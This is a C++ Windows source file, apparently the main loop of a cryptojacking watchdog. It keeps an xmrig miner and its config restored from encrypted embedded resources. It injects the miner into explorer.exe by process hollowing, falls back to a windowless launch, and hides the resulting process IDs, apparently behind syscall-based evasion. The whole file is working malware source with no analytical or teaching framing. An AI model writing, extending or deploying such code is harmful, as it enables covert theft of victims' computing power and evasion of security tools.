#include <windows.h>
#include <thread>
#include <chrono>
#include <string>
#include "resource.h"
#include "hollowing.h"
#include "utils.h"

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    HANDLE hWatchdogMutex = CreateMutexW(NULL, TRUE, L"Global\\WatchdogMutex");
    if (GetLastError() == ERROR_ALREADY_EXISTS) {
        return 0;
    }

    if (!SW4_Initialize()) {
        return 1;
    }

    while (true) {
        HANDLE hMinerProcess = NULL;
        std::wstring workDir = GetWorkDirectory();
        std::wstring minerPath = workDir + L"\\xmrig.exe";
        std::wstring configPath = workDir + L"\\config.json";

        // Restore miner if missing
        if (GetFileAttributesW(minerPath.c_str()) == INVALID_FILE_ATTRIBUTES) {
            if (!WriteDecryptedResourceToFile(IDR_MINER_WATCHDOG, minerPath.c_str())) {
                std::this_thread::sleep_for(std::chrono::seconds(30));
                continue;
            }
        }

        // Restore config.json if missing
        if (GetFileAttributesW(configPath.c_str()) == INVALID_FILE_ATTRIBUTES) {
            WriteRawResourceToFile(IDR_CONFIG, configPath.c_str());
        }

        // Inject miner into explorer.exe (or start directly as fallback)
        bool started = false;
        if (InjectPEFromFileWithHandle(L"C:\\Windows\\explorer.exe", minerPath.c_str(), &hMinerProcess)) {
            DWORD pid = GetProcessId(hMinerProcess);
            AddHiddenPID(pid);
            WaitForSingleObject(hMinerProcess, INFINITE);
            CloseHandle(hMinerProcess);
            started = true;
        }

        if (!started) {
            STARTUPINFOW si = { sizeof(si) };
            PROCESS_INFORMATION pi = {0};
            if (CreateProcessW(minerPath.c_str(), NULL, NULL, NULL, FALSE,
                               CREATE_NO_WINDOW, NULL, workDir.c_str(), &si, &pi)) {
                AddHiddenPID(pi.dwProcessId);
                WaitForSingleObject(pi.hProcess, INFINITE);
                CloseHandle(pi.hProcess);
                CloseHandle(pi.hThread);
                started = true;
            }
        }

        if (!started) {
            std::this_thread::sleep_for(std::chrono::seconds(30));
        }
    }

    CloseHandle(hWatchdogMutex);
    return 0;
}